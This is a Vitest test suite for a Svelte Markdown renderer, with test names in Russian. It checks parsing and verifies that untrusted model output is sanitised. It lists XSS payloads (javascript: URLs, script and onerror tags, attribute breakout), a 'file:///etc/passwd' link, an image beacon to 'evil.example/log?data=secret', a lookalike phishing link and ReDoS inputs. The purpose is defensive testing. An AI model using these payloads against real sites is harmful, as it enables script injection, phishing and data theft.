import { render } from 'svelte/server'
import { describe, expect, test } from 'vitest'
import Markdown from './Markdown.svelte'
import { parseInline, parseMarkdown, plainText, safeUrl, type Block, type Inline } from './markdown'

const html = (text: string) => render(Markdown, { props: { text, onlink: () => {}, oncopy: async () => {} } }).body
const links = (nodes: Inline[]): string[] =>
  nodes.flatMap((n) => (n.type === 'link' ? [n.url] : 'children' in n ? links(n.children) : []))

describe('блоки', () => {
  test('заголовки, абзацы, линия', () => {
    expect(parseMarkdown('## Итог\n\nтекст\nещё\n\n---').map((b) => b.type)).toEqual(['heading', 'paragraph', 'hr'])
  })

  test('списки: вложенность, нумерация с любого числа', () => {
    const [ul, ol] = parseMarkdown('- один\n  - внутри\n- два\n\n3. три\n4. четыре')
    expect(ul).toMatchObject({ type: 'list', ordered: false })
    if (ul.type !== 'list') throw new Error()
    expect(ul.items).toHaveLength(2)
    expect(ul.items[0].map((b) => b.type)).toEqual(['paragraph', 'list'])
    expect(ol).toMatchObject({ type: 'list', ordered: true, start: 3 })
  })

  test('код: разметка внутри не действует, незакрытый блок идёт до конца', () => {
    expect(parseMarkdown('```js\nconst a = **1**\n```')).toEqual([{ type: 'code', lang: 'js', text: 'const a = **1**' }])
    expect(parseMarkdown('```\nпока идёт\nответ')).toEqual([{ type: 'code', lang: '', text: 'пока идёт\nответ' }])
  })

  test('таблица: выравнивание, экранированная черта, недостающие ячейки', () => {
    const [t] = parseMarkdown('| А | Б |\n|:--|--:|\n| 1 \\| 2 | `a|b` |\n| 3 |')
    expect(t).toMatchObject({ type: 'table', align: ['left', 'right'] })
    if (t.type !== 'table') throw new Error()
    expect(t.rows).toHaveLength(2)
    expect(t.rows[0]).toEqual([[{ type: 'text', text: '1 | 2' }], [{ type: 'code', text: 'a|b' }]])
    expect(t.rows[1][1]).toEqual([])
  })

  test('цитата и текст без разметки', () => {
    const blocks = parseMarkdown('> **важно**\n\n```\nкод\n```')
    expect(blocks[0].type).toBe('quote')
    expect(plainText(blocks)).toBe('важно\nБлок кода.')
  })
})

describe('строки', () => {
  test('выделение', () => {
    expect(parseInline('**a *b* c** ~~d~~')).toEqual([
      {
        type: 'strong',
        children: [
          { type: 'text', text: 'a ' },
          { type: 'em', children: [{ type: 'text', text: 'b' }] },
          { type: 'text', text: ' c' },
        ],
      },
      { type: 'text', text: ' ' },
      { type: 'del', children: [{ type: 'text', text: 'd' }] },
    ])
  })

  test('не разметка: snake_case, умножение с пробелами, незакрытые маркеры, экранирование', () => {
    for (const s of ['snake_case_name', '2 * 3 * 4', '**пока идёт', 'a ` b']) {
      expect(parseInline(s)).toEqual([{ type: 'text', text: s }])
    }
    expect(parseInline('\\*нет\\*')).toEqual([{ type: 'text', text: '*нет*' }])
  })

  test('звёздочки внутри кода не закрывают выделение', () => {
    expect(parseInline('**use `**kw` here**')).toEqual([
      {
        type: 'strong',
        children: [
          { type: 'text', text: 'use ' },
          { type: 'code', text: '**kw' },
          { type: 'text', text: ' here' },
        ],
      },
    ])
  })

  test('ссылки: обычная, голый адрес, скобки и точка в конце', () => {
    expect(links(parseInline('[вики](https://ru.wikipedia.org/wiki/C_(язык)) и https://example.org/a.'))).toEqual([
      'https://ru.wikipedia.org/wiki/C_(%D1%8F%D0%B7%D1%8B%D0%BA)',
      'https://example.org/a',
    ])
  })
})

describe('недоверенный ответ', () => {
  test.each([
    'javascript:alert(1)',
    'JaVaScRiPt:alert(1)',
    ' javascript:alert(1)',
    'java\nscript:alert(1)',
    'java\tscript:alert(1)',
    '\u0001javascript:alert(1)',
    'data:text/html,<script>alert(1)</script>',
    'vbscript:x',
    'file:///etc/passwd',
    'encrypt://settings/',
    'blob:https://a.b/c',
    '//evil.example',
    '/relative',
    'https://bank.example@evil.example/',
    'https://user:pass@evil.example/',
  ])('адрес не открывается: %j', (url) => {
    expect(safeUrl(url)).toBeNull()
    expect(links(parseInline(`[нажми](${url})`))).toEqual([])
    expect(links(parseInline(`[нажми](<${url}>)`))).toEqual([])
    expect(html(`[нажми](${url})`)).not.toContain('href')
  })

  test.each([
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<a href="javascript:alert(1)">x</a>',
    '<svg/onload=alert(1)>',
    '<iframe src="//evil.example"></iframe>',
    '**<b onmouseover=alert(1)>x</b>**',
    '# <style>*{display:none}</style>',
    '```\n</code></pre><script>alert(1)</script>\n```',
    '`<script>alert(1)</script>`',
    '| <img src=x onerror=alert(1)> | b |\n|---|---|\n| <script>1</script> | 2 |',
    '```"><img/src=x/onerror=alert(1)>\nx\n```',
    '&lt;script&gt;alert(1)&lt;/script&gt;',
  ])('HTML остаётся текстом: %j', (source) => {
    // Убираем атрибуты в кавычках и проверяем, какие теги реально попали в разметку.
    const tags = [...html(source).matchAll(/<([a-z][a-z0-9]*)[^>]*>/gi)].map((m) => m[1].toLowerCase())
    for (const bad of ['script', 'img', 'iframe', 'style', 'b', 'a']) expect(tags).not.toContain(bad)
    expect(html(source)).not.toMatch(/<[^>]*\son\w+=/i)
  })

  test('адрес ссылки не выходит из атрибута', () => {
    const out = html('[x](https://a.example/"onmouseover="alert(1))')
    expect(out).not.toMatch(/<a[^>]*"\s*onmouseover=/i)
  })

  test('картинки не загружаются: ни img, ни запроса, только ссылка', () => {
    const out = html('![схема](https://evil.example/log?data=secret)')
    expect(out).not.toContain('<img')
    expect(out).toContain('схема')
  })

  test('текст ссылки притворяется другим сайтом: показываем настоящий', () => {
    const host = (s: string) => parseInline(s).flatMap((n) => (n.type === 'link' ? [n.host] : []))[0]
    expect(host('[https://bank.example/login](https://evil.example/)')).toBe('evil.example')
    expect(host('[**bank.example**](https://evil.example/)')).toBe('evil.example')
    expect(host('[bank.example](https://www.bank.example/)')).toBeNull()
    expect(host('[условия возврата](https://aurora.example/)')).toBeNull()
  })

  test.each([
    ['звёздочки', '*'.repeat(50_000)],
    ['звёздочки с буквами', '*a '.repeat(20_000)],
    ['двойные', '**a '.repeat(20_000)],
    ['скобки', '['.repeat(50_000)],
    ['ссылки', '[a]('.repeat(20_000)],
    ['ссылки с закрывающей скобкой', '[a]('.repeat(20_000) + ')'],
    ['обратные кавычки', '`a``b'.repeat(10_000)],
    ['цитаты', '>'.repeat(20_000)],
    ['списки', '- '.repeat(20_000)],
    ['подчёркивания', '_a __b '.repeat(10_000)],
    ['таблица', '|a'.repeat(10_000) + '\n' + '|-'.repeat(10_000)],
  ])('не подвешивает разбор: %s', (_, source) => {
    const start = performance.now()
    parseMarkdown(source)
    expect(performance.now() - start).toBeLessThan(500)
  })

  test('вложенность ограничена', () => {
    const depth = (b: Block[]): number => 1 + Math.max(0, ...b.map((x) => (x.type === 'quote' ? depth(x.children) : 0)))
    expect(depth(parseMarkdown('> '.repeat(200) + 'x'))).toBeLessThan(12)
  })
})
